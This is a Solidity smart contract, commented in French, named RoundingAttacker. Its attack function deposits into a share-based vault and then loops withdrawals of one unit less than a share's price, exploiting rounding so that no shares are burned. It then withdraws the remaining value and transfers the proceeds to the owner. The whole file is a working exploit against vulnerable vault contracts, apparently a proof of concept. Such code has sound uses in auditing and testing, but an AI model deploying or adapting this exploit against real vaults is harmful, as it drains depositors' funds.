// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IShareVault {
    function deposit(uint256 assets) external returns (uint256);
    function withdraw(uint256 assets) external returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function sharesOf(address user) external view returns (uint256);
}

/// @title RoundingAttacker — répète des retraits « juste sous le prix d'une part »
contract RoundingAttacker {
    IERC20 public immutable asset;
    IShareVault public immutable vault;
    address public immutable owner;

    constructor(IERC20 asset_, IShareVault vault_) {
        asset = asset_;
        vault = vault_;
        owner = msg.sender;
    }

    /// @param depositAmount actifs déposés pour obtenir au moins 1 part
    /// @param rounds        nombre de retraits gratuits tentés
    function attack(uint256 depositAmount, uint256 rounds) external {
        require(msg.sender == owner, "not owner");
        asset.approve(address(vault), depositAmount);
        vault.deposit(depositAmount);

        for (uint256 i = 0; i < rounds; i++) {
            if (vault.sharesOf(address(this)) == 0) break;
            uint256 pricePerShare = vault.convertToAssets(1);
            if (pricePerShare < 2) break;
            vault.withdraw(pricePerShare - 1);
        }
        // On récupère ensuite la valeur des parts restantes, intactes
        uint256 remaining = vault.convertToAssets(vault.sharesOf(address(this)));
        if (remaining > 0) vault.withdraw(remaining);

        asset.transfer(owner, asset.balanceOf(address(this)));
    }
}
